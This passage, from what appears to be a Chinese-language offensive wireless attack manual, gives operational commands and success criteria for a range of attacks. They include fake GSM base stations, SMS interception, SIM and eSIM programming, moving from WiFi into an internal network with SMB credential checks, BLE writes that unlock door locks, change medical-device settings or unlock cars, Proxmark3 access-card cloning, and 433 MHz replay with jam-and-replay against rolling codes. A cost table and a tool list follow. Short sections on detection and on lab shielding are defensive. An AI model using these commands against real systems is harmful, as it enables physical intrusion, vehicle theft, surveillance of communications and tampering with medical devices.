./ccch_scan -i 127.0.0.1 -a 1                    # 扫 ARFCN 1 的 CCCH
./osmocon -p /dev/ttyUSB0 -m c123xor ../target/firmware/board/compal_e88/layer1.highram.bin
```
**判据**：手机在 `osmo-nitb` 的 VTY 里出现（`show subscriber` 有 IMSI）并能收到短信（2G 单向认证，网络侧不需要 SIM 认证就能下发）= 降级链落点。门槛判据：`osmo-bts-trx` 起不来先看 `osmo-trx` 报的时钟/采样率错误；C118 路线必须先 `osmocon` 下线成功，进不去就没有 layer23。
### 21 · SIM 卡与 eSIM：pySim 读，lpac 装
**硬件**：PC/SC 读卡器（ACR38U / Gemalto IDBridge CT30）+ 可编程卡（sysmoUSIM / 5ber）；eSIM 用 ES10 读卡器。
```bash
git clone https://github.com/osmocom/pysim && cd pysim && pip install -r requirements.txt
./pySim-read.py -p 0                             # 判据：ICCID/IMSI/Ki(如有)/ADM 全打出来
./pySim-shell.py -p 0                            # shell：verify_adm 3838383838383838 → select MF → read_record ..
./pySim-prog.py -p 0 -n TestSIM -i 001010000000001 -m 00101 \
  -k 00112233445566778899AABBCCDDEEFF -o 000102030405060708090A0B0C0D0E0F \
  -a 89490000000000000000 -s 89860000000000000000
sudo apt install pcscd && sudo systemctl enable --now pcscd
git clone https://github.com/estkme-group/lpac && cd lpac && mkdir build && cd build && cmake .. && make
./lpac chip info                                 # 判据：EID + 支持的 ES10 版本
./lpac profile list                              # 判据：ICCID / state(enabled|disabled)
./lpac profile download -s "LPA:1$smdp.example.com$MATCHING-ID" -m MATCHING-ID
./lpac profile enable --iccid 8986000000000000000
```
**判据**：`pySim-read` 能读出 Ki/OPc 的卡才是可编程卡（商用卡对 Ki 返回 `6985` = 条件不满足，读不到）；写卡后插进手机能量到信号并附着 = 全套参数正确。eSIM 判据：`profile list` 里两条、`state=enabled` 那条能上网。
### 22 · 短信拦截：实验室里跑 osmo-bts，现网靠 A5/0
**硬件**：osmo-trx + LimeSDR/USRP（发），或 gr-gsm + RTL-SDR（只收现网明文）。
```bash
grgsm_livemon -f 935.2M -g 30
tshark -i lo -f 'udp port 4729' -Y 'gsm_sms' -T fields -e gsm_sms.tp-oa -e gsm_sms.tp-da -e gsm_sms.sms_text
grgsm_decode -c capture.cfile -f 935.2M -m BCCH -t 0 -v
pip install smspdu && python3 -c "from smspdu import SMS_SUBMIT; print(SMS_SUBMIT.from_pdu('<PDU hex>').text)"
telnet 127.0.0.1 4242 ; OsmoNITB> sms send 001010000000001 TestSender Hello-from-lab
```
**判据**：`tshark` 的 `gsm_sms.sms_text` 出明文（只在 A5/0 或未加密时成立）；Wireshark 里 GSM 层显示 `Cipher Mode Command (A5/1)` 就需要 Kc，判据是 `gsm_a.dtap` 的 ciphering algorithm 字段。实验室判据：手机收到短信、`osmo-nitb` 日志出 `SMS delivery report`。

## 五、无线作为入口
### 23 · 从 WiFi 到内网：PSK 之后是标准的平地
**硬件**：无（拿到 PSK/EAP 凭据即可）。
```bash
wpa_supplicant -i wlan0 -c <(wpa_passphrase "Corp-WiFi" 'password') -B
sudo dhclient wlan0 && iw dev wlan0 link                 # 判据：Connected to + 拿到 IP
sudo arp-scan -l -I wlan0
sudo nmap -sn 10.0.0.0/24 -oA lan
sudo nmap -sS -p 22,80,139,443,445,3389,5985,8080 -iL <(grep Up lan.gnmap | awk '{print $2}') -oA svc
netexec smb 10.0.0.0/24 -u '<user>' -p '<pass>' --shares --sessions
netsh wlan show profiles                                  # Windows 侧：导出 802.1X 配置
netsh wlan export profile name="Corp" folder=. key=clear   # XML 里 <EAP> 给 EAP 类型/服务器名/证书哈希
wpa_supplicant -i wlan0 -c eap.conf -B                     # eap.conf: eap=TLS identity="alice" client_cert/private_key
```
**判据**：`iw dev wlan0 link` 出 BSSID + 信号；`arp-scan` 出网关与至少一台主机；`netexec smb` 出 `[+]` 行 = 拿到第一台可用凭据的机器。失败判据：有 PSK 但只落到隔离 VLAN（`nmap -sn` 只有网关响应），此时入口价值归零，转 802.1X 的账号线。
### 24 · 从 BLE 到设备：门锁、医疗、车钥匙三类目标面
**硬件**：nRF52840 dongle / CSR 4.0（枚举），HackRF ×2（PHY 层中继）。
```bash
gatttool -b <LOCK_MAC> -I
> connect
> characteristics                     # 记下 write 的 handle
> char-write-cmd 0x0018 01
sudo bettercap -iface hci0            # ble.recon on → ble.enum <DEV_MAC> → ble.sniff on（抓配对与后续写）
git clone https://github.com/teslamotors/vehicle-command && cd vehicle-command && go build ./cmd/tesla-control
./tesla-control -ble -key-file private.pem -vin <VIN> lock
```
**判据**：门锁类写入后锁体电机动作/指示灯变化；医疗类设备屏显数值改变或 App 侧出现"设置已下发"；车钥匙类车门解锁（BLE 数字钥匙要先有配对私钥；PHY 中继不碰密码学，两只 SDR 一收一发即可）。失败判据：写特征值返回 `0x05 Insufficient Authentication`（需配对）或 `0x03 Write Not Permitted`（只读）。
### 25 · 从 RFID 到物理：克隆一张门禁卡
**硬件**：Proxmark3（Easy 够用）+ 空白卡（Mifare gen1a/gen2 magic card 或 T5577）。
```bash
pm3 --> hf search                        # 判卡型：Mifare Classic 1K/4K、DESFire、NTAG
pm3 --> hf mf autopwn                    # 出全 key + dump
pm3 --> hf mf dump --1k                  # hf-mf-<UID>-dump.bin
pm3 --> hf mf cload -f hf-mf-<UID>-dump.bin                                    # 写 gen1a magic card
pm3 --> hf mf wrbl --blk 0 -k FFFFFFFFFFFF -d 11223344440804006263646566676869  # gen2/CUID 改 UID+SAK+ATQA
pm3 --> hf 14a sim -t 1 -u 11223344      # 手机/读卡器侧直接模拟
pm3 --> lf em 410x clone --id 0F0368568B
pm3 --> lf hid clone --id 2006ABCDEF
```
**判据**：克隆卡贴原读卡器 → 门开（读卡器只看 UID/扇区 0，不校验芯片签名）。失败判据：`hf search` 报 `MIFARE DESFire` / `CPU card` / `iClass SE`（密钥在安全元件内，扇区读不出、UID 不可写），只剩 `hf 14a sim` 中继这条路。
### 26 · 从 433 MHz 到物理：车库门与道闸
**硬件**：Flipper Zero（便携）或 HackRF（整段 IQ 回放）。
```bash
hackrf_transfer -r gate.iq -f 433920000 -s 2000000 -g 32 -l 40 -n 4000000      # 整段录
hackrf_transfer -t gate.iq -f 433920000 -s 2000000 -x 40 -a 1 -R               # 整段放
rfcat -r                                                                        # 只发解出的 payload
d.setFreq(433920000); d.setMdmModulation(MOD_ASK_OOK); d.setMdmDRate(2000); d.setMdmSyncMode(0); d.setMaxPower()
d.RFxmit(b'\xaa\xaa\xaa\xaa\xaa\x8e\xe8\xee\x8e\xee\xe8\xe0' * 6)
```
Flipper Zero：`Sub-GHz → Read` 存 .sub → `Saved → Send`；未知协议用 `Read Raw` 存原始边沿。
**判据**：门/闸动作。**滚动码判据**：第一次成功、第二次无效，两次录制 IQ 不等长且 URH 解出的 payload 每次不同（HCS301）—— 改干扰+重放（先发同频噪声压住遥控器上行，再放刚抓到那帧），或直接打接收端配对模式。

## 六、硬件与成本
### 27 · 各手法的最低硬件成本
| 手法 | 最低硬件 | 价格（RMB） | 说明 |
|---|---|---|---|
| 433/315 录制回放 | ESP32 + CC1101 模块 | 40–80 | 自己写 Arduino 收发，够做固定码 |
| 433/315 现成件 | Flipper Zero | 1400–1700 | 带屏带库，现场最快 |
| 433 整段 IQ 回放 | HackRF One + TCXO | 1900–2400 | 不关心协议时的万能路 |
| rfcat 脚本化 | YARD Stick One | 900–1300 | CC1111，自定义调制 |
| BLE 枚举 | nRF52840 dongle / CSR4.0 | 60–150 | nRF Sniffer + Wireshark |
| BLE 嗅探劫持 | Micro:Bit + btlejack 固件 | 100–200 | 要刷固件 |
| Zigbee 嗅探 | CC2531 / CC2652 | 60–300 | 只收 |
| Zigbee 注入 | ApiMote | 400–900 | 可发可注 |
| Z-Wave 入网/嗅探 | Aeotec Z-Stick Gen5 | 400–700 | Zniffer 固件 |
| Z-Wave 全空口 | USRP B210（EZ-Wave） | 12000–16000 | 研究级 |
| RFID 全功能 | Proxmark3 Easy | 200–350 | autopwn/nested/clone 全覆盖 |
| RFID 只读 | ACR122U + mfoc | 180–260 | 只能 nested |
| WiFi 抓包注入 | Alfa AWUS036NHA（AR9271） | 200–300 | 2.4G 稳，5G 不行 |
| WiFi 5G/6E | Alfa AWUS036AXML | 500–800 | MT7921AU，6GHz monitor |
| GPS 欺骗 | HackRF + TCXO + 衰减器 | 2000–2600 | 天线与衰减器别省 |
| GSM 只收 | RTL-SDR v3 | 100–160 | gr-gsm + IMSI-catcher |
| LTE 假 eNB | USRP B210 / BladeRF 2.0 | 4000–16000 | srsRAN 4G |
| 2G 假 BTS | Motorola C118 + 数据线 | 150–400 | osmocom-bb，机型受限 |
| SIM 读写 | ACR38U + sysmoUSIM | 100 + 150 | pysim |
| eSIM | 5ber / ES10 读卡器 | 200–600 | lpac |
| 屏蔽 | Faraday 袋 / 屏蔽箱 | 100–300 / 3000–20000 | 实验室必备 |
### 28 · 天线与距离：算清楚再买功放
`FSPL(dB) = 32.44 + 20log10(f MHz) + 20log10(d km)`。433 MHz 在 1 km 处 85.2 dB，2.4 GHz 100.0 dB，5.8 GHz 107.7 dB。每 +6 dB 距离翻倍，每 +20 dB 距离 ×10。四分之一波长：315 MHz = 23.8 cm、433.92 MHz = 17.3 cm、868 MHz = 8.6 cm、2.4 GHz = 3.1 cm、13.56 MHz 是线圈不是鞭。
```bash
rtl_power -f 433.0M:435.0M:10k -i 1 -e 30 ant_a.csv
rtl_power -f 433.0M:435.0M:10k -i 1 -e 30 ant_b.csv
awk -F, '{print $3}' ant_a.csv | sort -n | tail -1     # 峰值列（Hz, dBm, dBm ...）
```
实测量级（HackRF，开阔地，433 MHz，TX 约 +10 dBm）：随机短线 10–30 m；1/4λ 鞭 50–100 m；6 dBi Yagi 200–400 m；再加 2 W 功放（+33 dBm）约 ×1.5–2。2.4 GHz 用 19 dBi 平板视距 300–500 m，穿一堵承重墙掉 15–25 dB。室内多径会把上述数值砍半，同一位置 RSSI 抖动 >10 dB 就是多径在吃信号。
**判据**：换天线后 `rtl_power` 峰值抬升 ≥6 dB 才算真增益；只抬噪声底不抬峰值 = 前端饱和或天线失谐（先看 `hw tune` 的电压）。

## 七、检测与实验室边界（技术侧）
### 29 · 无线侧检测：WIDS 看行为，频谱看能量
**硬件**：Kismet 用 monitor 网卡；频谱用 RTL-SDR/HackRF。
```bash
sudo kismet -c wlan0 --no-ncurses
grep -iE 'DEAUTHFLOOD|KARMA|BSSTIMESTAMP|PROBENOISE' /var/log/kismet/Kismet-*.alert | tail -40
rtl_power -f 925M:960M:25k -i 2 -e 300 gsm.csv
kal -s GSM900 -g 40                                  # kalibrate：GSM 频点与功率
sudo iw dev wlan0 scan | awk '/^BSS/{b=$2} /SSID:/{s=$0} /RSN:/{print b, s}' | sort | uniq -c | sort -rn | head
```
**判据**：Kismet 的 `DEAUTHFLOOD` 触发（短时间 deauth 帧超阈值）；`BSSTIMESTAMP` 触发 = 同一 BSSID 的 beacon 时间戳跳变（克隆 AP 典型特征）；同 SSID 多个 BSSID 且其中一个加密套件从 WPA2 掉到开放 = Evil Twin。频谱侧：`rtl_power` 里某频点能量比基线高 20 dB 且持续 >60 秒（假基站/干扰源）。
### 30 · 实验室环境：Faraday cage 与屏蔽箱
**硬件**：双层铝/铜网屏蔽箱（衰减 40–80 dB @100 MHz–3 GHz）、馈通滤波器、光纤 USB 延长、50 Ω 假负载与衰减器。
```bash
hackrf_sweep -f 400:1000 -w 100000 -1 -r outside.csv
hackrf_sweep -f 400:1000 -w 100000 -1 -r inside.csv
python3 - <<'PY'
import csv, statistics
def med(p):
    v=[float(r[6]) for r in csv.reader(open(p)) if len(r)>6 and r[6].replace('-','').isdigit()]
    return statistics.median(v)
print("outside", med("outside.csv"), "inside", med("inside.csv"))
PY
```
接线规矩：所有穿箱线走馈通滤波（USB 用光纤隔离），线缆本身当天线会把屏蔽箱变成摆设。发射测试一律串 30–40 dB 衰减器 + 假负载，先在箱内把功率压到 -60 dBm 量级再逐步放开。
**判据**：箱内底噪比箱外低 ≥30 dB（`hackrf_sweep` 的 dBm 中位数差）；箱内发 433 MHz 时箱外 3 m 处 RTL-SDR 收不到可解帧 = 屏蔽成立。失败判据：只降 5–10 dB，问题在门缝导电衬垫或穿箱线未滤波。

## 八、工具清单

| 名称 | GitHub | 硬件 | 用途 |
|---|---|---|---|
| rtl-sdr | https://github.com/librtlsdr/librtlsdr | RTL-SDR | 采集、rtl_fm、rtl_power |
| rtl_433 | https://github.com/merbanan/rtl_433 | RTL-SDR | 315/433/868 设备解码 |
| hackrf | https://github.com/greatscottgadgets/hackrf | HackRF One | 收发、扫频、回放 |
| gnuradio | https://github.com/gnuradio/gnuradio | 任意 SDR | 流图框架（grcc 无头跑） |
| gqrx | https://github.com/gqrx-sdr/gqrx | 任意 SDR | 频谱 + 解调 + 远程控制 |
| urh | https://github.com/jopohl/urh | RTL-SDR/HackRF | 协议逆向、自动解调、重放 |
| inspectrum | https://github.com/miek/inspectrum | 离线 IQ | 瀑布图、符号定时 |
| csdr | https://github.com/ha7ilm/csdr | 离线 | cu8/cf32 互转 |
| SoapySDR | https://github.com/pothosware/SoapySDR | 全部 SDR | 统一驱动层 |
| rfcat | https://github.com/atlas0fd00m/rfcat | YARD Stick One | Sub-GHz 脚本收发 |
| flipperzero-firmware | https://github.com/flipperdevices/flipperzero-firmware | Flipper Zero | Sub-GHz/NFC/RFID 便携工具链 |
| unleashed-firmware | https://github.com/DarkFlippers/unleashed-firmware | Flipper Zero | 扩频段、更多 Sub-GHz 协议 |
| gr-lora_sdr | https://github.com/tapparelj/gr-lora_sdr | HackRF/USRP | LoRa PHY 收发 |
| gr-lora | https://github.com/rpp0/gr-lora | USRP | LoRa 解调（老牌实现） |
| lora-packet-python | https://github.com/nunomcruz/lora-packet-python | — | LoRaWAN 帧加解密/MIC |
| lorawan-parser | https://github.com/tanupoo/lorawan-parser | — | PHYPayload 字段解析 |
| chirpstack | https://github.com/chirpstack/chirpstack | SX1302 网关 | 实验 LoRaWAN 核心网 |
| killerbee | https://github.com/riverloopsec/killerbee | ApiMote/CC2531 | Zigbee 嗅探/重放/泛洪 |
| zigbee2mqtt | https://github.com/Koenkk/zigbee2mqtt | CC2652/CC2531 | Touchlink 与设备接管 |
| node-zwave-js | https://github.com/zwave-js/node-zwave-js | Z-Stick | Z-Wave 入网、S0/S2、Zniffer |
| EZ-Wave | https://github.com/curehsu/EZ-Wave | USRP B210 | Z-Wave 空口嗅探 testbed |
| bettercap | https://github.com/bettercap/bettercap | WiFi/BLE 网卡 | wifi.ap、ble.recon/enum/write |
| btlejack | https://github.com/virtualabs/btlejack | Micro:Bit | BLE 嗅探与连接劫持 |
| bluepy | https://github.com/IanHarvey/bluepy | CSR4.0 | BLE GATT 脚本化 |
| knob | https://github.com/francozappa/knob | 双适配器 | KNOB 熵降级攻击 |
| proxmark3 | https://github.com/RfidResearchGroup/proxmark3 | Proxmark3 | HF/LF 全流程 |
| mfoc | https://github.com/nfc-tools/mfoc | ACR122U/PN532 | Mifare Classic nested |
| libnfc | https://github.com/nfc-tools/libnfc | PN532 | NFC 底层读写 |
| gps-sdr-sim | https://github.com/osqzss/gps-sdr-sim | HackRF | GPS L1 信号生成 |
| hcxdumptool | https://github.com/ZerBea/hcxdumptool | monitor 网卡 | PMKID/EAPOL 抓取 |
| hcxtools | https://github.com/ZerBea/hcxtools | — | pcapng → 22000 |
| hashcat | https://github.com/hashcat/hashcat | GPU | 22000/5500 破解 |
| reaver-wps-fork-t6x | https://github.com/t6x/reaver-wps-fork-t6x | monitor 网卡 | WPS PIN 与 PixieDust |
| bully | https://github.com/aanarchyy/bully | monitor 网卡 | WPS 备用实现 |
| hostapd-mana | https://github.com/sensepost/hostapd-mana | AP 网卡 | Evil Twin / Karma / WPE |
| hostapd-wpe | https://github.com/OpenSecurityResearch/hostapd-wpe | AP 网卡 | 802.1X 抓 MSCHAPv2 |
| eaphammer | https://github.com/s0lst1c3/eaphammer | AP 网卡 | EAP 攻击一条命令 |
| wifiphisher | https://github.com/wifiphisher/wifiphisher | AP 网卡 | 钓鱼门户 |
| mdk4 | https://github.com/aircrack-ng/mdk4 | monitor 网卡 | deauth/beacon/auth 泛洪 |
| aircrack-ng | https://github.com/aircrack-ng/aircrack-ng | monitor 网卡 | 抓包、注入、破解 |
| dragondrain-and-time | https://github.com/vanhoefm/dragondrain-and-time | monitor 网卡 | WPA3 SAE 侧信道与泛洪 |
| gr-gsm | https://github.com/osmocom/gr-gsm | USRP/RTL | GSM 空口收 |
| IMSI-catcher | https://github.com/Oros42/IMSI-catcher | SDR | IMSI/TMSI/IMEI 提取 |
| srsRAN_4G | https://github.com/srsran/srsRAN_4G | USRP/BladeRF | 4G 假 eNB + 假 EPC |
| osmocom-bb | https://github.com/osmocom/osmocom-bb | C118/C123 | 2G 假 BTS 与层 2/3 工具 |
| pysim | https://github.com/osmocom/pysim | PC/SC 读卡器 | SIM 读/写/编程 |
| lpac | https://github.com/estkme-group/lpac | eSIM 读卡器 | eSIM profile 下载/切换 |
| kalibrate-rtl | https://github.com/ttsou/kalibrate-rtl | RTL-SDR | GSM 频点与功率扫描 |
| kismet | https://github.com/kismetwireless/kismet | monitor 网卡 | WIDS 与告警 |

**交叉索引**：BadUSB/RFID 物理入口的社工剧本在 `edge-social/EDGE-AND-SOCIAL.md`；拿到 PSK/证书之后的内网动作走 `credential-lateral/CREDENTIAL-LATERAL-MANUAL.md`；打下来的 IoT 设备做固件提取走 `hardware-firmware/HARDWARE-FIRMWARE.md`；空口只作初始入口时的全链编排见 `post-exp-ops/README.md`。
